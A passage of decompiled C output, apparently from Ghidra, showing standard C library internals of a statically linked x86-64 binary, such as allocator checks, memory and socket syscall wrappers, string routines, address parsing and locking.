  if (*(char *)(lVar12 + -3) != '\0') {
    uVar2 = (uint)(byte)((char)*(undefined2 *)(lVar12 + -2) + 1);
  }
  if (*(char *)(lVar12 + -4) != '\0') {
    do {
    } while( true );
  }
  if (((uVar8 < (ulong)(long)(int)uVar2) &&
      (uVar10 = uVar10 >> 5 | uVar8, uVar10 = uVar10 | uVar10 >> 2,
      uVar2 = uVar2 & ((uint)uVar10 | (uint)(uVar10 >> 4)), uVar8 < (ulong)(long)(int)uVar2)) &&
     (uVar2 = (uVar2 - (int)uVar8) - 1, uVar8 < (ulong)(long)(int)uVar2)) {
    do {
    } while( true );
  }
  if (uVar2 != 0) {
    *(short *)(lVar12 + -2) = (short)uVar2;
    *(undefined1 *)(lVar12 + -3) = 0xe0;
    lVar12 = lVar12 + (int)(uVar2 << 4);
    *(undefined1 *)(lVar12 + -4) = 0;
  }
  lVar4 = *(long *)(lVar4 + 0x10);
  cVar6 = '\0';
  *(byte *)(lVar12 + -3) = bVar14;
  *(short *)(lVar12 + -2) = (short)((lVar12 - lVar4) - 0x10U >> 4);
  iVar9 = ((int)lVar11 - (int)lVar12) - (int)param_1;
  if (iVar9 != 0) {
    *(undefined1 *)(lVar11 + -iVar9) = 0;
    if (iVar9 < 5) {
      *(byte *)(lVar12 + -3) = (*(byte *)(lVar12 + -3) & 0x1f) + (char)iVar9 * ' ';
      return lVar12;
    }
    *(int *)(lVar11 + -4) = iVar9;
    cVar6 = -0x60;
    *(undefined1 *)(lVar11 + -5) = 0;
    bVar14 = *(byte *)(lVar12 + -3);
  }
  *(byte *)(lVar12 + -3) = (bVar14 & 0x1f) + cVar6;
  return lVar12;
}

// ---- FUN_004088a0 @ 004088a0 ----

bool FUN_004088a0(ulong param_1)

{
  ulong uVar1;
  uint uVar2;
  int iVar3;
  ulong uVar4;
  long lVar5;
  uint uVar6;
  bool bVar7;
  
  if ((param_1 & 0xf) != 0) {
    do {
    } while( true );
  }
  uVar4 = (ulong)*(ushort *)(param_1 - 2);
  uVar2 = *(byte *)(param_1 - 3) & 0x1f;
  uVar6 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
      } while( true );
    }
    uVar4 = (ulong)*(int *)(param_1 - 8);
    if (*(int *)(param_1 - 8) < 0x10000) {
      do {
      } while( true );
    }
  }
  iVar3 = (int)uVar4;
  lVar5 = param_1 - (long)(iVar3 << 4);
  uVar1 = *(ulong *)(lVar5 + -0x10);
  if (lVar5 + -0x10 != *(long *)(uVar1 + 0x10)) {
    do {
    } while( true );
  }
  if ((*(byte *)(uVar1 + 0x20) & 0x1f) < uVar2) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x18) >> uVar6 & 1) != 0) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x1c) >> uVar6 & 1) != 0) {
    do {
    } while( true );
  }
  if (*(long *)(uVar1 & 0xfffffffffffff000) != DAT_0040e180) {
    do {
    } while( true );
  }
  uVar6 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar6 < 0x30) {
    if (iVar3 < (int)(uVar2 * *(ushort *)(&DAT_0040c280 + (ulong)uVar6 * 2))) {
      do {
      } while( true );
    }
    if ((int)((uVar2 + 1) * (uint)*(ushort *)(&DAT_0040c280 + (ulong)uVar6 * 2)) <= iVar3) {
LAB_00408972:
      do {
      } while( true );
    }
    if (*(ulong *)(uVar1 + 0x20) < 0x1000) goto LAB_0040897d;
  }
  else {
    if ((~*(ushort *)(uVar1 + 0x20) & 0xfc0) != 0) goto LAB_00408972;
    if (*(ulong *)(uVar1 + 0x20) < 0x1000) {
      return true;
    }
  }
  if (((*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) >> 4) - 1 < uVar4) {
    do {
    } while( true );
  }
LAB_0040897d:
  uVar2 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if (0x2f < (byte)uVar2) {
    return true;
  }
  bVar7 = false;
  if (((*(byte *)(uVar1 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(uVar1 + 0x20))) {
    bVar7 = (*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) - 0x10 <
            (ulong)(long)(int)((uint)*(ushort *)(&DAT_0040c280 + (ulong)uVar2 * 2) << 4);
  }
  return bVar7;
}

// ---- thunk_FUN_0040acd0 @ 00408a40 ----

void thunk_FUN_0040acd0(void)

{
  FUN_0040acd0();
  return;
}

// ---- FUN_00408a50 @ 00408a50 ----

void FUN_00408a50(undefined8 param_1,int param_2)

{
  long lVar1;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  syscall();
  FUN_00406ca0(0x10,(long)param_2);
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_00408ac0 @ 00408ac0 ----

void FUN_00408ac0(void)

{
  return;
}

// ---- FUN_00408ad0 @ 00408ad0 ----
undefined8
FUN_00408ad0(undefined8 param_1,ulong param_2,int param_3,uint param_4,undefined8 param_5,
            ulong param_6)

{
  undefined8 uVar1;
  undefined4 *puVar2;
  
  if ((param_6 & 0xfff) != 0) {
    puVar2 = (undefined4 *)FUN_004069c0();
    *puVar2 = 0x16;
    return 0xffffffffffffffff;
  }
  if (0x7ffffffffffffffe < param_2) {
    puVar2 = (undefined4 *)FUN_004069c0();
    *puVar2 = 0xc;
    return 0xffffffffffffffff;
  }
  if ((param_4 & 0x10) != 0) {
    FUN_00408ac0();
  }
  syscall();
  uVar1 = FUN_00406ca0(9,param_2,(long)param_3);
  return uVar1;
}

// ---- FUN_00408bc0 @ 00408bc0 ----

void FUN_00408bc0(ulong param_1,long param_2,int param_3)

{
  syscall();
  FUN_00406ca0(10,(param_1 + 0xfff + param_2 & 0xfffffffffffff000) - (param_1 & 0xfffffffffffff000),
               (long)param_3);
  return;
}

// ---- FUN_00408c00 @ 00408c00 ----

void FUN_00408c00(undefined8 param_1,undefined8 param_2)

{
  FUN_00408ac0();
  syscall();
  FUN_00406ca0(0xb,param_2);
  return;
}

// ---- FUN_00408c40 @ 00408c40 ----

void FUN_00408c40(int param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00409aa0(0x2b,(long)param_1,param_2,param_3,0,0,0);
  FUN_00406ca0(uVar1);
  return;
}

// ---- FUN_00408c80 @ 00408c80 ----

void FUN_00408c80(undefined8 param_1,undefined8 param_2,undefined4 param_3,undefined8 param_4)

{
  syscall();
  FUN_00406ca0(0x31,param_2,param_3,param_4,0,0);
  return;
}

// ---- FUN_00408cb0 @ 00408cb0 ----

void FUN_00408cb0(int param_1,undefined8 param_2,undefined4 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00409aa0(0x2a,(long)param_1,param_2,param_3,0,0,0);
  FUN_00406ca0(uVar1);
  return;
}

// ---- FUN_00408cf0 @ 00408cf0 ----

void FUN_00408cf0(void)

{
  syscall();
  FUN_00406ca0(0x33);
  return;
}

// ---- FUN_00408d20 @ 00408d20 ----

void FUN_00408d20(undefined8 param_1,int param_2,int param_3,undefined8 param_4,undefined8 param_5)

{
  syscall();
  FUN_00406ca0(0x37,(long)param_2,(long)param_3,param_4,param_5,0);
  return;
}

// ---- FUN_00408d50 @ 00408d50 ----

uint FUN_00408d50(uint param_1)

{
  return param_1 >> 0x18 | (param_1 & 0xff0000) >> 8 | (param_1 & 0xff00) << 8 | param_1 << 0x18;
}

// ---- FUN_00408d60 @ 00408d60 ----

ushort FUN_00408d60(ushort param_1)

{
  return param_1 << 8 | param_1 >> 8;
}

// ---- FUN_00408d70 @ 00408d70 ----

undefined4 FUN_00408d70(undefined8 param_1)

{
  int iVar1;
  undefined4 uVar2;
  long in_FS_OFFSET;
  undefined4 local_14;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00408dc0(param_1,&local_14);
  uVar2 = 0xffffffff;
  if (iVar1 != 0) {
    uVar2 = local_14;
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_004069b0();
}

// ---- FUN_00408dc0 @ 00408dc0 ----

undefined8 FUN_00408dc0(char *param_1,long param_2)

{
  char cVar1;
  undefined8 uVar2;
  int iVar3;
  long lVar4;
  long in_FS_OFFSET;
  char *local_60;
  undefined1 local_58 [16];
  undefined1 local_48 [16];
  long local_30;
  
  lVar4 = 0;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_58 = (undefined1  [16])0x0;
  local_48 = (undefined1  [16])0x0;
  do {
    uVar2 = FUN_00409610(param_1,&local_60,0);
    *(undefined8 *)(local_58 + lVar4 * 8) = uVar2;
    if ((local_60 == param_1) ||
       (((cVar1 = *local_60, cVar1 != '\0' && (cVar1 != '.')) || (9 < (int)*param_1 - 0x30U))))
    break;
    if (cVar1 == '\0') {
      iVar3 = (int)lVar4;
      if (iVar3 == 1) {
LAB_00408eb7:
        local_48._0_8_ = local_58._8_8_ & 0xffff;
        local_58._8_8_ = (ulong)local_58._8_8_ >> 0x10;
LAB_00408ec3:
        local_48._8_8_ = local_48._0_8_ & 0xff;
        local_48._0_8_ = (ulong)local_48._0_8_ >> 8;
      }
      else {
        if (iVar3 == 2) goto LAB_00408ec3;
        if (iVar3 == 0) {
          local_58._8_8_ = ZEXT48(local_58._0_4_ & 0xffffff);
          local_58._0_8_ = (ulong)local_58._0_8_ >> 0x18;
          goto LAB_00408eb7;
        }
      }
      lVar4 = 0;
      goto LAB_00408e78;
    }
    lVar4 = lVar4 + 1;
    param_1 = local_60 + 1;
  } while (lVar4 != 4);
LAB_00408e42:
  uVar2 = 0;
  goto LAB_00408e44;
  while( true ) {
    *(char *)(param_2 + lVar4) = (char)*(ulong *)(local_58 + lVar4 * 8);
    lVar4 = lVar4 + 1;
    if (lVar4 == 4) break;
LAB_00408e78:
    if (0xff < *(ulong *)(local_58 + lVar4 * 8)) goto LAB_00408e42;
  }
  uVar2 = 1;
LAB_00408e44:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004069b0();
  }
  return uVar2;
}

// ---- FUN_00408f00 @ 00408f00 ----

void FUN_00408f00(undefined8 param_1,int param_2,undefined8 param_3,undefined8 param_4)

{
  syscall();
  FUN_00406ca0(0x32,(long)param_2,0,param_4,0,0);
  return;
}

// ---- FUN_00408f30 @ 00408f30 ----

uint FUN_00408f30(uint param_1)

{
  return param_1 >> 0x18 | (param_1 & 0xff0000) >> 8 | (param_1 & 0xff00) << 8 | param_1 << 0x18;
}

// ---- FUN_00408f40 @ 00408f40 ----

ushort FUN_00408f40(ushort param_1)

{
  return param_1 << 8 | param_1 >> 8;
}

// ---- FUN_00408f50 @ 00408f50 ----

void FUN_00408f50(void)

{
  FUN_00408f60();
  return;
}

// ---- FUN_00408f60 @ 00408f60 ----

void FUN_00408f60(int param_1,undefined8 param_2,undefined8 param_3,int param_4,undefined8 param_5,
                 undefined8 param_6)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00409aa0(0x2d,(long)param_1,param_2,param_3,(long)param_4,param_5,param_6);
  FUN_00406ca0(uVar1);
  return;
}

// ---- FUN_00408fa0 @ 00408fa0 ----

void FUN_00408fa0(void)

{
  FUN_00408fb0();
  return;
}

// ---- FUN_00408fb0 @ 00408fb0 ----

void FUN_00408fb0(int param_1,undefined8 param_2,undefined8 param_3,int param_4,undefined8 param_5,
                 undefined4 param_6)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00409aa0(0x2c,(long)param_1,param_2,param_3,(long)param_4,param_5,param_6);
  FUN_00406ca0(uVar1);
  return;
}

// ---- FUN_00408ff0 @ 00408ff0 ----

void FUN_00408ff0(undefined8 param_1,int param_2,int param_3,undefined8 param_4,undefined4 param_5)

{
  syscall();
  FUN_00406ca0(0x36,(long)param_2,(long)param_3,param_4,param_5,0);
  return;
}

// ---- FUN_00409020 @ 00409020 ----
void FUN_00409020(undefined8 param_1,int param_2,int param_3,undefined8 param_4)

{
  syscall();
  FUN_00406ca0(0x29,(long)param_2,(long)param_3,param_4,0,0);
  return;
}

// ---- FUN_004090e0 @ 004090e0 ----

ulong FUN_004090e0(void)

{
  DAT_0040e528 = DAT_0040e528 * 0x5851f42d4c957f2d + 1;
  return DAT_0040e528 >> 0x21;
}

// ---- FUN_00409110 @ 00409110 ----

void FUN_00409110(void)

{
  return;
}

// ---- FUN_00409120 @ 00409120 ----

void FUN_00409120(void)

{
  return;
}

// ---- FUN_00409140 @ 00409140 ----

int FUN_00409140(void)

{
  long lVar1;
  long lVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined **ppuVar5;
  undefined **ppuVar6;
  undefined4 *puVar7;
  long *in_FS_OFFSET;
  bool bVar8;
  undefined4 local_d4;
  undefined1 local_c8 [136];
  long local_40;
  
  local_40 = in_FS_OFFSET[5];
  FUN_00409110(0xffffffff);
  FUN_00409480(local_c8);
  if (DAT_0040e103 < '\x01') {
    iVar3 = FUN_0040b320();
    puVar4 = (undefined4 *)FUN_004069c0();
    bVar8 = iVar3 == 0;
    local_d4 = *puVar4;
  }
  else {
    ppuVar5 = &PTR_DAT_0040df80;
    FUN_00409110(0xffffffff);
    ppuVar6 = &PTR_DAT_0040df80;
    FUN_00409110(0xffffffff);
    FUN_00409110(0xffffffff);
    FUN_00409ad0();
    do {
      if (*(long *)*ppuVar6 != 0) {
        FUN_00409970();
      }
      ppuVar6 = ppuVar6 + 1;
    } while (ppuVar6 != &PTR_DAT_0040dfd0);
    FUN_00407570(0xffffffff);
    FUN_00409120();
    lVar1 = *in_FS_OFFSET;
    lVar2 = *(long *)(lVar1 + 0x18);
    iVar3 = FUN_0040b320();
    puVar4 = (undefined4 *)FUN_004069c0();
    local_d4 = *puVar4;
    puVar7 = DAT_0040c2e0;
    if (iVar3 == 0) {
      for (; DAT_0040c2e0 = puVar7, lVar1 != lVar2; lVar2 = *(long *)(lVar2 + 0x18)) {
        *(undefined4 *)(lVar2 + 0x30) = 0xffffffff;
        puVar7 = DAT_0040c2e0;
      }
      if (puVar7 != (undefined4 *)0x0) {
        *puVar7 = 0;
        puVar7[1] = 0;
      }
    }
    FUN_00409120();
    bVar8 = iVar3 == 0;
    FUN_00407570(bVar8);
    do {
      while (puVar7 = *(undefined4 **)*ppuVar5, puVar7 != (undefined4 *)0x0) {
        if (iVar3 == 0) {
          do {
            ppuVar5 = ppuVar5 + 1;
            *puVar7 = 0;
            if (ppuVar5 == &PTR_DAT_0040dfd0) goto LAB_00409312;
            puVar7 = *(undefined4 **)*ppuVar5;
          } while (puVar7 != (undefined4 *)0x0);
          break;
        }
        do {
          ppuVar6 = ppuVar5;
          FUN_00409a50();
          ppuVar5 = ppuVar6 + 1;
          if (ppuVar5 == &PTR_DAT_0040dfd0) goto LAB_00409312;
        } while (*(long *)*ppuVar5 != 0);
        ppuVar5 = ppuVar6 + 2;
        if (ppuVar5 == &PTR_DAT_0040dfd0) goto LAB_00409312;
      }
      ppuVar5 = ppuVar5 + 1;
    } while (ppuVar5 != &PTR_DAT_0040dfd0);
LAB_00409312:
    FUN_00409ae0();
    if (iVar3 != 0) {
      FUN_00409110(0);
    }
    FUN_00409110(bVar8);
    FUN_00409110(bVar8);
  }
  FUN_004094a0(local_c8);
  FUN_00409110(bVar8);
  if (iVar3 < 0) {
    *puVar4 = local_d4;
  }
  if (local_40 != in_FS_OFFSET[5]) {
    FUN_004069b0();
  }
  return iVar3;
}

// ---- FUN_00409370 @ 00409370 ----

void FUN_00409370(int param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 ulong *param_5)

{
  ulong uVar1;
  ulong uVar2;
  undefined8 uVar3;
  long *plVar4;
  long in_FS_OFFSET;
  long local_28;
  long local_20;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_5 == (ulong *)0x0) {
    plVar4 = (long *)(undefined1 *)0x0;
  }
  else {
    uVar1 = *param_5;
    uVar2 = param_5[1];
    if ((long)(uVar1 | uVar2) < 0) {
      FUN_00406ca0(0xffffffffffffffea);
      goto LAB_00409411;
    }
    local_20 = 999999;
    local_28 = 0x7fffffffffffffff;
    plVar4 = &local_28;
    if ((long)uVar2 / 1000000 <= (long)(0x7fffffffffffffff - uVar1)) {
      local_28 = (long)uVar2 / 1000000 + uVar1;
      local_20 = (long)uVar2 % 1000000;
      plVar4 = &local_28;
    }
  }
  uVar3 = thunk_FUN_00409aa0(0x17,(long)param_1,param_2,param_3,param_4,plVar4,0);
  FUN_00406ca0(uVar3);
LAB_00409411:
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004069b0();
  }
  return;
}

// ---- FUN_00409460 @ 00409460 ----

undefined1  [16] FUN_00409460(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}

// ---- FUN_00409480 @ 00409480 ----

undefined1  [16] FUN_00409480(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}

// ---- FUN_004094a0 @ 004094a0 ----

undefined1  [16] FUN_004094a0(void)

{
  syscall();
  return ZEXT816(0xe);
}

// ---- FUN_004094c0 @ 004094c0 ----

void FUN_004094c0(undefined8 param_1,int param_2)

{
  syscall();
  FUN_00406ca0(0x3e,(long)param_2);
  return;
}

// ---- FUN_004094f0 @ 004094f0 ----

undefined8 FUN_004094f0(ulong *param_1,int param_2)

{
  undefined4 *puVar1;
  
  if ((param_2 - 1U < 0x40) && (2 < param_2 - 0x20U)) {
    *param_1 = *param_1 | 1L << ((byte)(param_2 - 1U) & 0x3f);
    return 0;
  }
  puVar1 = (undefined4 *)FUN_004069c0();
  *puVar1 = 0x16;
  return 0xffffffff;
}

// ---- FUN_00409540 @ 00409540 ----

undefined8 FUN_00409540(undefined8 *param_1)

{
  *param_1 = 0;
  return 0;
}

// ---- FUN_00409550 @ 00409550 ----

undefined8 FUN_00409550(undefined4 param_1,undefined8 param_2)

{
  int iVar1;
  undefined8 uVar2;
  long lVar3;
  undefined8 *puVar4;
  long in_FS_OFFSET;
  undefined8 local_148 [20];
  undefined8 local_a8;
  undefined8 local_a0 [16];
  undefined4 local_20;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  puVar4 = local_a0;
  for (lVar3 = 0x12; lVar3 != 0; lVar3 = lVar3 + -1) {
    *puVar4 = 0;
    puVar4 = puVar4 + 1;
  }
  local_20 = 0x10000000;
  local_a8 = param_2;
  iVar1 = FUN_0040b580(param_1,&local_a8,local_148);
  uVar2 = 0xffffffffffffffff;
  if (-1 < iVar1) {
    uVar2 = local_148[0];
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_004069b0();
}

// ---- FUN_004095e0 @ 004095e0 ----

int FUN_004095e0(void)

{
  int iVar1;
  int *piVar2;
  
  iVar1 = FUN_00409b80();
  if (iVar1 != 0) {
    piVar2 = (int *)FUN_004069c0();
    *piVar2 = iVar1;
    iVar1 = -1;
  }
  return iVar1;
}

// ---- FUN_00409610 @ 00409610 ----

void FUN_00409610(long param_1,long *param_2,undefined4 param_3)

{
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  long local_110;
  undefined8 local_108;
  long local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_108 = 0xffffffffffffffff;
  local_110 = param_1;
  local_c0 = param_1;
  FUN_0040a8d0(auStack_118,0);
  FUN_0040a280(auStack_118,param_3,1,0xffffffffffffffff);
  if (param_2 != (long *)0x0) {
    *param_2 = param_1 + (local_110 - local_c0) + local_50;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_004096c0 @ 004096c0 ----

void FUN_004096c0(long param_1,long *param_2,undefined4 param_3)

{
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  long local_110;
  undefined8 local_108;
  long local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_108 = 0xffffffffffffffff;
  local_110 = param_1;
  local_c0 = param_1;
  FUN_0040a8d0(auStack_118,0);
  FUN_0040a280(auStack_118,param_3,1,0x8000000000000000);
  if (param_2 != (long *)0x0) {
    *param_2 = param_1 + (local_110 - local_c0) + local_50;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_00409780 @ 00409780 ----

int FUN_00409780(byte *param_1,byte *param_2)

{
  byte *pbVar1;
  long lVar2;
  uint uVar3;
  byte bVar4;
  
  bVar4 = *param_1;
  uVar3 = (uint)*param_2;
  lVar2 = 1;
  if (bVar4 == *param_2) {
    do {
      if (bVar4 == 0) {
        return -uVar3;
      }
      bVar4 = param_1[lVar2];
      pbVar1 = param_2 + lVar2;
      uVar3 = (uint)*pbVar1;
      lVar2 = lVar2 + 1;
    } while (bVar4 == *pbVar1);
  }
  return bVar4 - uVar3;
}

// ---- FUN_004097e0 @ 004097e0 ----

long FUN_004097e0(ulong *param_1)

{
  ulong *puVar1;
  ulong *puVar2;
  ulong uVar3;
  
  uVar3 = (ulong)param_1 & 7;
  puVar2 = param_1;
  while( true ) {
    if (uVar3 == 0) {
      uVar3 = ~*puVar2 & *puVar2 + 0xfefefefefefefeff;
      while ((uVar3 & 0x8080808080808080) == 0) {
        puVar1 = puVar2 + 1;
        puVar2 = puVar2 + 1;
        uVar3 = ~*puVar1 & *puVar1 + 0xfefefefefefefeff;
      }
      for (; (char)*puVar2 != '\0'; puVar2 = (ulong *)((long)puVar2 + 1)) {
      }
      return (long)puVar2 - (long)param_1;
    }
    if ((char)*puVar2 == '\0') break;
    puVar2 = (ulong *)((long)puVar2 + 1);
    uVar3 = (ulong)puVar2 & 7;
  }
  return (long)puVar2 - (long)param_1;
}

// ---- FUN_0040986d @ 0040986d ----

undefined8 * FUN_0040986d(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 *puVar1;
  ulong uVar2;
  uint uVar3;
  
  puVar1 = param_1;
  if (7 < param_3) {
    uVar2 = (ulong)param_1 & 7;
    while (uVar2 != 0) {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      param_3 = param_3 - 1;
      uVar2 = (ulong)((long)param_1 + 1) & 7;
      param_1 = (undefined8 *)((long)param_1 + 1);
      param_2 = (undefined8 *)((long)param_2 + 1);
    }
  }
  for (uVar2 = param_3 >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
    *param_1 = *param_2;
    param_2 = param_2 + 1;
    param_1 = param_1 + 1;
  }
  uVar3 = (uint)param_3 & 7;
  if ((param_3 & 7) != 0) {
    do {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      uVar3 = uVar3 - 1;
      param_2 = (undefined8 *)((long)param_2 + 1);
      param_1 = (undefined8 *)((long)param_1 + 1);
    } while (uVar3 != 0);
  }
  return puVar1;
}

// ---- FUN_0040989f @ 0040989f ----

byte * FUN_0040989f(byte *param_1,byte param_2,ulong param_3)

{
  long lVar1;
  uint uVar2;
  ulong uVar3;
  byte *pbVar4;
  
  lVar1 = (ulong)param_2 * 0x101010101010101;
  uVar2 = (uint)param_3;
  if (param_3 < 0x7f) {
    if (uVar2 != 0) {
      *param_1 = param_2;
      param_1[param_3 - 1] = param_2;
      if (2 < uVar2) {
        *(short *)(param_1 + 1) = (short)lVar1;
        *(short *)(param_1 + (param_3 - 3)) = (short)lVar1;
        if (6 < uVar2) {
          *(int *)(param_1 + 3) = (int)lVar1;
          *(int *)(param_1 + (param_3 - 7)) = (int)lVar1;
          if (0xe < uVar2) {
            *(long *)(param_1 + 7) = lVar1;
            *(long *)(param_1 + (param_3 - 0xf)) = lVar1;
            if (0x1e < uVar2) {
              *(long *)(param_1 + 0xf) = lVar1;
              *(long *)(param_1 + 0x17) = lVar1;
              *(long *)(param_1 + (param_3 - 0x1f)) = lVar1;
              *(long *)(param_1 + (param_3 - 0x17)) = lVar1;
              if (0x3e < uVar2) {
                *(long *)(param_1 + 0x1f) = lVar1;
                *(long *)(param_1 + 0x27) = lVar1;
                *(long *)(param_1 + 0x2f) = lVar1;
                *(long *)(param_1 + 0x37) = lVar1;
                *(long *)(param_1 + (param_3 - 0x3f)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x37)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x2f)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x27)) = lVar1;
              }
            }
          }
        }
      }
    }
    return param_1;
  }
  *(long *)(param_1 + (param_3 - 8)) = lVar1;
  pbVar4 = param_1;
  if (((ulong)param_1 & 0xf) != 0) {
    uVar3 = (ulong)(-(int)param_1 & 0xf);
    *(long *)param_1 = lVar1;
    *(long *)(param_1 + 8) = lVar1;
    param_3 = param_3 - uVar3;
    pbVar4 = param_1 + uVar3;
  }
  for (param_3 = param_3 >> 3; param_3 != 0; param_3 = param_3 - 1) {
    *(long *)pbVar4 = lVar1;
    pbVar4 = pbVar4 + 8;
  }
  return param_1;
}

// ---- FUN_00409970 @ 00409970 ----
void FUN_00409970(int *param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  cVar1 = DAT_0040e103;
  if (DAT_0040e103 != '\0') {
    LOCK();
    iVar5 = *param_1;
    if (iVar5 == 0) {
      *param_1 = -0x7fffffff;
      iVar5 = 0;
    }
    UNLOCK();
    if (cVar1 < '\0') {
      DAT_0040e103 = '\0';
      if (iVar5 == 0) {
        return;
      }
    }
    else if (iVar5 == 0) {
      return;
    }
    iVar4 = 10;
    do {
      if (iVar5 < 0) {
        iVar3 = iVar5;
        iVar5 = iVar5 + 0x7fffffff;
      }
      else {
        iVar3 = iVar5 + -0x7fffffff;
      }
      LOCK();
      iVar2 = *param_1;
      if (iVar5 == iVar2) {
        *param_1 = iVar3;
        iVar2 = iVar5;
      }
      UNLOCK();
      if (iVar5 == iVar2) {
        return;
      }
      iVar4 = iVar4 + -1;
      iVar5 = iVar2;
    } while (iVar4 != 0);
    LOCK();
    iVar5 = *param_1;
    *param_1 = *param_1 + 1;
    UNLOCK();
    iVar5 = iVar5 + 1;
    do {
      iVar4 = iVar5;
      if (iVar5 < 0) {
        syscall();
        iVar4 = iVar5 + 0x7fffffff;
      }
      LOCK();
      iVar5 = *param_1;
      if (iVar4 == iVar5) {
        *param_1 = iVar4 + -0x80000000;
        iVar5 = iVar4;
      }
      UNLOCK();
    } while (iVar4 != iVar5);
  }
  return;
}

// ---- FUN_00409a50 @ 00409a50 ----
undefined1  [16] FUN_00409a50(uint *param_1,undefined8 param_2,undefined8 param_3)

{
  uint uVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  uVar2 = (ulong)*param_1;
  if ((int)*param_1 < 0) {
    LOCK();
    uVar1 = *param_1;
    uVar2 = (ulong)uVar1;
    *param_1 = *param_1 + 0x7fffffff;
    UNLOCK();
    if (uVar1 != 0x80000001) {
      param_3 = 1;
      uVar2 = 0xca;
      syscall();
    }
  }
  auVar3._8_8_ = param_3;
  auVar3._0_8_ = uVar2;
  return auVar3;
}

// ---- FUN_00409aa0 @ 00409aa0 ----

undefined1  [16]
FUN_00409aa0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_4;
  auVar1._0_8_ = param_1;
  return auVar1;
}

// ---- thunk_FUN_00409aa0 @ 00409ac0 ----

void thunk_FUN_00409aa0(void)

{
  FUN_00409aa0();
  return;
}

// ---- FUN_00409ad0 @ 00409ad0 ----

void FUN_00409ad0(void)

{
  FUN_00409b70(&DAT_0040e540);
  return;
}

// ---- FUN_00409ae0 @ 00409ae0 ----
undefined8 FUN_00409ae0(void)

{
  uint uVar1;
  int iVar2;
  
  uVar1 = DAT_0040e540;
  if (((DAT_0040e540 & 0x7fffffff) == 0x7fffffff) ||
     (iVar2 = DAT_0040e540 - 1, (DAT_0040e540 & 0x7fffffff) == 1)) {
    iVar2 = 0;
  }
  LOCK();
  DAT_0040e540 = iVar2;
  UNLOCK();
  if ((iVar2 == 0) && ((DAT_0040e544 != 0 || ((int)uVar1 < 0)))) {
    syscall();
  }
  return 0;
}

// ---- FUN_00409b70 @ 00409b70 ----

void FUN_00409b70(undefined8 param_1)

{
  FUN_0040b8f0(param_1,0);
  return;
}

// ---- FUN_00409b80 @ 00409b80 ----
undefined8 FUN_00409b80(uint param_1,long param_2)

{
  undefined8 uVar1;
  
  if ((param_2 == 0) || (uVar1 = 0x16, param_1 < 3)) {
    syscall();
    uVar1 = 0xfffffff2;
  }
  return uVar1;
}

// ---- FUN_00409bc0 @ 00409bc0 ----

long FUN_00409bc0(void)

{
  int iVar1;
  long lVar2;
  long in_FS_OFFSET;
  long local_28;
  long local_20;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00409cc0(2,&local_28);
  if ((iVar1 == 0) && (local_28 < 0x8637bd05af7)) {
    if (local_20 / 1000 <= local_28 * -1000000 + 0x7fffffffffffffff) {
      lVar2 = local_20 / 1000 + local_28 * 1000000;
      goto LAB_00409c36;
    }
  }
  lVar2 = -1;
LAB_00409c36:
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar2;
  }
  FUN_004069b0();
}

// ---- FUN_00409c60 @ 00409c60 ----

